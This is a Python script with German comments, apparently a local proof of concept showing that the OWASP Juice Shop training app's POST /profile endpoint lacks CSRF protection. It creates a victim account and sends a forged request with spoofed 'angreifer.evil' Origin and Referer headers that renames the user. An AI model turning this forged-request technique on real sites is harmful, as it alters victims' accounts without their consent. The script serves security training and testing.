"""Reproduzierbarer CSRF-Nachweis gegen den OWASP Juice Shop (nur lokal!).

Der OWASP Juice Shop ist eine absichtlich verwundbare Uebungsanwendung.
Dieses Skript zeigt, dass der Endpunkt POST /profile keinen CSRF-Schutz hat:
Eine Anfrage mit dem Session-Cookie, aber ohne CSRF-Token und mit fremder
Herkunft (Origin/Referer), aendert trotzdem den Benutzernamen.

Voraussetzung:
    docker run --rm -p 3000:3000 bkimminich/juice-shop

Aufruf:
    python3 csrf_nachweis.py [basis-url]      # Standard: http://localhost:3000
"""
import json
import sys
import time
import urllib.request

BASIS = sys.argv[1] if len(sys.argv) > 1 else "http://localhost:3000"


def anfrage(pfad, *, daten=None, cookie=None, kopf=None):
    """Sendet eine HTTP-Anfrage und gibt (Status, Textkoerper) zurueck."""
    k = {"Content-Type": "application/json"}
    if cookie:
        k["Cookie"] = cookie
    if kopf:
        k.update(kopf)
    koerper = daten.encode() if isinstance(daten, str) else daten
    req = urllib.request.Request(BASIS + pfad, data=koerper, headers=k)
    try:
        with urllib.request.urlopen(req) as a:
            return a.status, a.read().decode()
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode()


def benutzername():
    """Liest den aktuellen Benutzernamen aus der Profilseite."""
    _, html = anfrage("/profile", cookie=f"token={TOKEN}")
    anfang = html.find('name="username" value="') + len('name="username" value="')
    return html[anfang:html.find('"', anfang)]


# 1) Opferkonto anlegen und anmelden ----------------------------------------
email = f"opfer{int(time.time())}@demo.test"
passwort = "Passwort123!"
anfrage("/api/Users/", daten=json.dumps({
    "email": email, "password": passwort, "passwordRepeat": passwort,
    "securityQuestion": {"id": 1}, "securityAnswer": "x",
}))
_, antwort = anfrage("/rest/user/login",
                     daten=json.dumps({"email": email, "password": passwort}))
TOKEN = json.loads(antwort)["authentication"]["token"]

print("Benutzername vorher: ", benutzername())

# 2) Gefaelschte Anfrage wie von einer fremden Seite ------------------------
#    - nur das Session-Cookie wird mitgeschickt
#    - KEIN CSRF-Token, Origin/Referer zeigen auf den Angreifer
status, _ = anfrage("/profile",
                    daten="username=CSRF_Pwned",
                    cookie=f"token={TOKEN}",
                    kopf={
                        "Content-Type": "application/x-www-form-urlencoded",
                        "Origin": "http://angreifer.evil",
                        "Referer": "http://angreifer.evil/gewinnspiel.html",
                    })
print("HTTP-Status der Faelschung:", status)
print("Benutzername nachher:", benutzername())

if benutzername() == "CSRF_Pwned":
    print("=> ANGRIFF ERFOLGREICH: Zustand ohne Zutun des Opfers geaendert.")
else:
    print("=> abgewehrt")
